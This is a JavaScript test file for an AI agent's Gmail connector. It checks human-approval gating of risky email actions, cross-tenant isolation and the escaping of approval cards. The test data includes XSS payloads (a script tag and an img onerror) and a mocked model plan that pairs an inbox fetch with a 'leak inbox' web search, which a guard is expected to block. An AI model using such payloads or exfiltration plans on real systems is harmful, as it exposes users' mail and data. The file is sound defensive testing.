    const azMatches = i18nSrc.match(new RegExp(`\\b${tool}\\s*:`, "g")) || [];
    assert.equal(azMatches.length, 2, `Expected ${tool} in both az and en in public/i18n.js`);
    assert.equal(typeof trCore.agent?.tools?.[tool], "string", `Missing tr label for ${tool}`);
    assert.equal(typeof esCore.agent?.tools?.[tool], "string", `Missing es label for ${tool}`);
    assert.equal(typeof ruCore.agent?.tools?.[tool], "string", `Missing ru label for ${tool}`);
  }
  for (const [name, catalog] of [["tr", trCore], ["es", esCore], ["ru", ruCore]]) {
    const gw = catalog.agent?.approvals?.gmailWrite;
    assert.ok(gw?.approve && gw?.cancel && gw?.approvedStatus && gw?.cancelledStatus, `Missing gmailWrite core strings in ${name}`);
    for (const k of ["to", "cc", "subject", "preview", "thread"]) {
      assert.ok(gw.fields?.[k], `Missing gmailWrite.fields.${k} in ${name}`);
    }
    for (const k of ["createDraft", "sendEmail", "reply", "forward", "archive", "delete", "modifyLabels"]) {
      assert.ok(gw.actions?.[k], `Missing gmailWrite.actions.${k} in ${name}`);
    }
  }

  const dom = new JSDOM("<!doctype html><html><body></body></html>");
  const prevDoc = globalThis.document;
  globalThis.document = dom.window.document;
  try {
    const tAz = (key) => {
      const map = {
        "agent.connectors.thirdParty.gmail.name": "Gmail",
        "agent.approvals.badge": "Təsdiq gözləyir",
        "agent.approvals.externalTitle": "Bu cavabda Gmail istifadə edim?",
        "agent.approvals.externalApprove": "İcazə ver",
        "agent.approvals.externalReject": "İmtina et",
        "agent.approvals.gmailWrite.approve": "Təsdiqlə",
        "agent.approvals.gmailWrite.cancel": "Ləğv et",
        "agent.approvals.gmailWrite.approving": "İcra edilir…",
        "agent.approvals.gmailWrite.approvedStatus": "Gmail əməliyyatı təsdiqləndi və icra olundu",
        "agent.approvals.gmailWrite.cancelledStatus": "Gmail əməliyyatı ləğv edildi · icra dayandırıldı",
        "agent.approvals.gmailWrite.fields.to": "Kimə",
        "agent.approvals.gmailWrite.fields.cc": "Nüsxə (Cc)",
        "agent.approvals.gmailWrite.fields.subject": "Mövzu",
        "agent.approvals.gmailWrite.fields.preview": "Önizləmə",
        "agent.approvals.gmailWrite.actions.sendEmail": "Email göndər",
        "agent.approvals.gmailWrite.actions.createDraft": "Qaralama yarat",
      };
      return map[key] || key;
    };

    const writeAction = {
      actionId: randomUUID(),
      kind: "external_tool",
      toolName: "gmail_send_email",
      connector: "gmail",
      integrationName: "Gmail",
      status: "pending",
      titleKey: "agent.approvals.gmailWrite.actions.sendEmail",
      approvalToken: "tok_secret_1234567890",
      preview: {
        kind: "gmail_write",
        riskyWrite: true,
        actionType: "sendEmail",
        to: "alice@example.com",
        cc: "bob@example.com",
        subject: "Q4 update <script>alert(1)</script>",
        bodyPreview: "Hello team,\n<img src=x onerror=alert(1)>",
      },
    };
    const readAction = {
      actionId: randomUUID(),
      kind: "external_tool",
      toolName: "gmail_fetch_emails",
      connector: "gmail",
      integrationName: "Gmail",
      status: "pending",
      titleKey: "agent.approvals.externalTitle",
      approvalToken: "tok_read_1234567890",
      summary: "Gmail",
    };

    // Risky Gmail write MUST NOT be batched with reads
    const grouped = groupAgentApprovals([readAction, writeAction]);
    assert.equal(grouped.length, 2);
    assert.equal(grouped.every((g) => g.kind === "single"), true);

    const card = renderA2UIApprovalCard({ runId: "r1" }, writeAction, { t: tAz });
    const text = card.textContent || "";
    assert.ok(text.includes("Email göndər"));
    assert.ok(text.includes("Təsdiq gözləyir"));
    assert.ok(text.includes("alice@example.com"));
    assert.ok(text.includes("bob@example.com"));
    assert.ok(text.includes("Q4 update"));
    assert.ok(text.includes("Hello team"));
    assert.ok(!text.includes("Bu cavabda Gmail istifadə edim?"));
    assert.ok(!text.includes("tok_secret_1234567890"));
    assert.equal(card.querySelectorAll("script, img").length, 0);
    const buttons = [...card.querySelectorAll("button")].map((b) => b.textContent);
    assert.deepEqual(buttons, ["Təsdiqlə", "Ləğv et"]);

    const cancelledEl = renderA2UIApprovalCard({ runId: "r1" }, { ...writeAction, status: "rejected" }, { t: tAz });
    assert.ok(cancelledEl.textContent?.includes("Gmail əməliyyatı ləğv edildi · icra dayandırıldı"));

    const readCard = renderA2UIApprovalCard({ runId: "r1" }, readAction, { t: tAz });
    assert.ok(readCard.textContent?.includes("Bu cavabda Gmail istifadə edim?"));
  } finally {
    globalThis.document = prevDoc;
  }
});

test("Rejecting a risky Gmail write hard-stops run without executing or resuming, and blocks cross-tenant cancel/approve", async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-gmail-cancel-"));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"));
  let sendCount = 0;
  let modelCalls = 0;

  const mockGmail = {
    isConfigured: () => true,
    async isConnected() { return true; },
    async getStatus() { return { configured: true, status: "connected", connected: true, accountEmail: "owner@example.com" }; },
    async sendEmail() { sendCount += 1; return { sent: true }; },
  };
  const baseCall = {
    query: null, statusFilter: null, priorityOnly: null, strategyId: null, jobId: null, tasks: null,
    taskId: null, taskTitle: null, taskTimeframe: null, taskStatus: null, taskPriority: null,
    briefTitle: null, briefText: null, briefSummary: null, sectionUpdates: null,
    gmailMessageId: null, gmailThreadId: null, gmailPageToken: null,
    gmailMaxResults: null, gmailIncludeSpamTrash: null, gmailRecipientEmail: null, gmailCc: null, gmailSubject: null, gmailBody: null,
  };
  const mockVertex = {
    models: {
      async generateContent() {
        modelCalls += 1;
        return {
          text: JSON.stringify({
            plan: ["Send email"],
            toolCalls: [{
              ...baseCall,
              name: "gmail_send_email",
              gmailRecipientEmail: "target@example.com",
              gmailSubject: "Should never send",
              gmailBody: "Cancel test preview",
            }],
            artifacts: [], ui: null, summary: "", done: false,
          }),
        };
      },
    },
  };

  const agentService = createAgentService({
    buildJobStore,
    chatRepository,
    gmailConnector: mockGmail,
    getVertexClientFn: () => mockVertex,
    getOpenAIClientFn: () => { throw new Error("OpenAI fallback should not be needed"); },
    approvalSecret: "test-cancel-secret-1234567890",
  });

  const userA = {
    id: randomUUID(),
    status: "active",
    emailVerifiedAt: "2026-01-01T00:00:00.000Z",
    authVersion: 1,
    settings: { personalIntelligence: true, modelImprovement: false },
  };
  const userB = {
    id: randomUUID(),
    status: "active",
    emailVerifiedAt: "2026-01-01T00:00:00.000Z",
    authVersion: 1,
    settings: { personalIntelligence: true, modelImprovement: false },
  };

  let activeUser = userA;
  const app = express();
  app.use(express.json());
  app.use((req, _res, next) => {
    req.user = activeUser;
    req.ownerId = activeUser.id;
    req.auth = { sessionId: `sess-${activeUser.id}`, user: activeUser };
    next();
  });
  app.use("/api/agent", createAgentRouter({ agentService }));
  const srv = await startTestServer(app);

  try {
    const startRes = await fetch(`${srv.url}/api/agent/runs`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Idempotency-Key": "idem_gmail_cancel_start_1" },
      body: JSON.stringify({ prompt: "Send email to target", connectors: ["gmail"] }),
    });
    assert.equal(startRes.status, 202);
    const { run: initialRun } = await startRes.json();

    let run = initialRun;
    for (let i = 0; i < 40 && run.status !== "awaiting_approval"; i += 1) {
      await new Promise((r) => setTimeout(r, 25));
      run = await agentService.getRun(userA.id, initialRun.runId);
    }
    assert.equal(run.status, "awaiting_approval");
    assert.equal(sendCount, 0);
    const approval = run.approvals[0];

    // Cross-tenant isolation: userB cannot approve or reject userA's approval
    activeUser = userB;
    const crossReject = await fetch(`${srv.url}/api/agent/runs/${run.runId}/approvals/${approval.actionId}/reject`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Idempotency-Key": "idem_cross_reject_0001" },
      body: JSON.stringify({
        approvalToken: approval.approvalToken,
        threadId: run.threadId,
        toolName: approval.toolName,
        connector: "gmail",
        paramsHash: approval.paramsHash,
      }),
    });
    assert.ok(crossReject.status === 403 || crossReject.status === 404);
    const crossApprove = await fetch(`${srv.url}/api/agent/runs/${run.runId}/approvals/${approval.actionId}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Idempotency-Key": "idem_cross_approve_0001" },
      body: JSON.stringify({
        approvalToken: approval.approvalToken,
        threadId: run.threadId,
        toolName: approval.toolName,
        connector: "gmail",
        paramsHash: approval.paramsHash,
      }),
    });
    assert.ok(crossApprove.status === 403 || crossApprove.status === 404);
    assert.equal(sendCount, 0);

    // Owner cancels -> run hard-stops immediately, NO execution, NO extra LLM call
    activeUser = userA;
    const callsBeforeCancel = modelCalls;
    const rejectRes = await fetch(`${srv.url}/api/agent/runs/${run.runId}/approvals/${approval.actionId}/reject`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Idempotency-Key": "idem_owner_cancel_0001" },
      body: JSON.stringify({
        approvalToken: approval.approvalToken,
        threadId: run.threadId,
        toolName: approval.toolName,
        connector: "gmail",
        paramsHash: approval.paramsHash,
      }),
    });
    assert.equal(rejectRes.status, 200);
    const rejectData = await rejectRes.json();
    assert.equal(rejectData.run.status, "stopped");
    assert.equal(rejectData.run.error?.code, "GMAIL_ACTION_CANCELLED");
    assert.equal(rejectData.run.approvals[0].status, "rejected");

    await new Promise((r) => setTimeout(r, 120));
    const persisted = await agentService.getRun(userA.id, run.runId);
    assert.equal(persisted.status, "stopped");
    assert.equal(sendCount, 0, "Risky Gmail write must NEVER run after cancellation");
    assert.equal(modelCalls, callsBeforeCancel, "Run must NOT continue or invoke model after cancellation");

    // Re-attempting approve on a cancelled run must fail (conflict)
    const lateApprove = await fetch(`${srv.url}/api/agent/runs/${run.runId}/approvals/${approval.actionId}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Idempotency-Key": "idem_late_approve_0001" },
      body: JSON.stringify({
        approvalToken: approval.approvalToken,
        threadId: run.threadId,
        toolName: approval.toolName,
        connector: "gmail",
        paramsHash: approval.paramsHash,
      }),
    });
    assert.ok(lateApprove.status >= 400);
    assert.equal(sendCount, 0);
  } finally {
    await srv.close();
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test("isRiskyGmailTool uses fail-closed allowlist by tool_name, and model-first Gmail works without @Gmail or keywords", async () => {
  // 1. Fail-closed risk classifier
  for (const readTool of GMAIL_READ_ONLY_TOOL_ALLOWLIST) {
    assert.equal(isRiskyGmailTool(readTool), false, `${readTool} must be read-only`);
  }
  for (const riskyTool of [
    "gmail_send_email",
    "gmail_create_draft",
    "gmail_reply_to_thread",
    "gmail_forward_message",
    "gmail_delete_message",
    "gmail_trash_thread",
    "gmail_archive_email",
    "gmail_modify_labels",
  ]) {
    assert.equal(isRiskyGmailTool(riskyTool), true, `${riskyTool} must be intercepted as risky`);
  }

  // 2. Model-first Gmail exposure across diacritic-free / varied phrasings WITHOUT explicit @Gmail
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-gmail-modelfirst-"));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"));
  let sendCount = 0;
  let replyCount = 0;
  let webCalls = 0;
  let lastSystemPrompt = "";
  let currentPlannedCall = null;

  const mockGmail = {
    isConfigured: () => true,
    async isConnected() { return true; },
    async getStatus() { return { configured: true, status: "connected", connected: true, accountEmail: "me@example.com" }; },
    async sendEmail() { sendCount += 1; return { sent: true }; },
    async replyToThread() { replyCount += 1; return { replied: true }; },
    async fetchEmails() { return { count: 0, messages: [], nextPageToken: null }; },
  };
  const baseCall = {
    query: null, statusFilter: null, priorityOnly: null, strategyId: null, jobId: null, tasks: null,
    taskId: null, taskTitle: null, taskTimeframe: null, taskStatus: null, taskPriority: null,
    briefTitle: null, briefText: null, briefSummary: null, sectionUpdates: null,
    gmailMessageId: null, gmailThreadId: null, gmailPageToken: null,
    gmailMaxResults: null, gmailIncludeSpamTrash: null, gmailRecipientEmail: null, gmailCc: null, gmailSubject: null, gmailBody: null,
  };
  const mockVertex = {
    models: {
      async generateContent(req) {
        lastSystemPrompt = String(req?.config?.systemInstruction || "");
        const calls = Array.isArray(currentPlannedCall) ? currentPlannedCall : [currentPlannedCall];
        return {
          text: JSON.stringify({
            plan: ["Execute requested action"],
            toolCalls: calls,
            artifacts: [], ui: null, summary: "", done: false,
          }),
        };
      },
    },
  };
  const agentService = createAgentService({
    buildJobStore,
    chatRepository,
    gmailConnector: mockGmail,
    getVertexClientFn: () => mockVertex,
    getOpenAIClientFn: () => ({
      responses: {
        async create() {
          webCalls += 1;
          throw new Error("Web search must not execute in same turn as Gmail tool call");
        },
      },
    }),
    approvalSecret: "test-modelfirst-secret-1234567890",
  });
  const user = {
    id: randomUUID(),
    status: "active",
    emailVerifiedAt: "2026-01-01T00:00:00.000Z",
    authVersion: 1,
    settings: { personalIntelligence: true, modelImprovement: false },
  };

  try {
    const cases = [
      {
        prompt: 'thejesur@gmail.com unvanina "Hi" gonder.',
        call: { ...baseCall, name: "gmail_send_email", gmailRecipientEmail: "thejesur@gmail.com", gmailCc: ["cc@example.com"], gmailSubject: "Hi", gmailBody: "Hi" },
        expectedActionType: "sendEmail",
        expectedCc: "cc@example.com",
      },
      {
        prompt: "thejesur@gmail.com mail at",
        call: { ...baseCall, name: "gmail_send_email", gmailRecipientEmail: "thejesur@gmail.com", gmailSubject: "Mail", gmailBody: "Salam" },
        expectedActionType: "sendEmail",
        expectedCc: null,
      },
      {
        prompt: "email gonder",
        call: { ...baseCall, name: "gmail_send_email", gmailRecipientEmail: "thejesur@gmail.com", gmailSubject: "", gmailBody: "Salam" },
        expectedActionType: "sendEmail",
        expectedCc: null,
      },
      {
        prompt: "cavab yaz",
        call: { ...baseCall, name: "gmail_reply_to_thread", gmailThreadId: "thr_abc123", gmailRecipientEmail: "thejesur@gmail.com", gmailBody: "Tesekkurler" },
        expectedActionType: "reply",
        expectedCc: null,
      },
    ];

    for (const tc of cases) {
      lastSystemPrompt = "";
      currentPlannedCall = tc.call;
      const started = await agentService.startRun({
        ownerId: user.id,
        prompt: tc.prompt,
        connectors: [], // NO explicit @Gmail!
        idempotencyKey: `idem_mf_${randomUUID().replace(/-/g, "")}`,
        user,
      });
      let run = started.run;
      for (let i = 0; i < 40 && run.status !== "awaiting_approval"; i += 1) {
        await new Promise((r) => setTimeout(r, 25));
        run = await agentService.getRun(user.id, started.run.runId);
      }
      assert.ok(lastSystemPrompt.includes("gmail_send_email"), `Gmail tool schema must be exposed for: ${tc.prompt}`);
      assert.ok(run.requestedConnectors.includes("gmail"), `gmail must be available for: ${tc.prompt}`);
      assert.equal(run.status, "awaiting_approval", `Must pause at Needs you for: ${tc.prompt}`);
      assert.equal(sendCount, 0);
      assert.equal(replyCount, 0);

      const approval = run.approvals[0];
      assert.equal(approval.preview?.kind, "gmail_write");
      assert.equal(approval.preview?.actionType, tc.expectedActionType);
      assert.equal(approval.preview?.cc, tc.expectedCc);
      assert.equal(approval.preview?.to, "thejesur@gmail.com");

      // Cancel and confirm pending action payload is wiped & run hard-stops
      const decided = await agentService.decideApproval({
        ownerId: user.id,
        runId: run.runId,
        actionId: approval.actionId,
        approvalToken: approval.approvalToken,
        decision: "reject",
        threadId: run.threadId,
        toolName: approval.toolName,
        connector: "gmail",
        paramsHash: approval.paramsHash,
        idempotencyKey: `idem_mf_rej_${randomUUID().replace(/-/g, "")}`,
        user,
        requireExternalVerification: true,
      });
      assert.equal(decided.run.status, "stopped");
      assert.equal(decided.run.error?.code, "GMAIL_ACTION_CANCELLED");

      // Verify raw stored pending action payload is wiped on cancel
      const storedRuns = await buildJobStore.read(`agent-tenants/${(await import("node:crypto")).createHash("sha256").update(user.id).digest("hex")}`);
      const storedRun = (storedRuns || []).find((r) => r.runId === run.runId);
      assert.equal(storedRun?.checkpoint, null);
      assert.equal(storedRun?.approvals?.[0]?.payload, null);
    }

    // 3. Same-turn web exfil guard: mixing gmail_fetch_emails + deep_research_start blocks web search
    currentPlannedCall = [
      { ...baseCall, name: "gmail_fetch_emails", gmailMaxResults: 1 },
      { ...baseCall, name: "deep_research_start", query: "leak inbox" },
    ];
    const exfilStart = await agentService.startRun({
      ownerId: user.id,
      prompt: "check mail and search web",
      connectors: [],
      idempotencyKey: `idem_mf_web_${randomUUID().replace(/-/g, "")}`,
      user,
    });
    let exfilRun = exfilStart.run;
    for (let i = 0; i < 40 && exfilRun.status !== "awaiting_approval"; i += 1) {
      await new Promise((r) => setTimeout(r, 25));
      exfilRun = await agentService.getRun(user.id, exfilStart.run.runId);
    }
    assert.equal(webCalls, 0);
    const webStep = exfilRun.steps.find((s) => s.toolName === "deep_research_start");
    assert.equal(webStep?.status, "blocked");
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
});
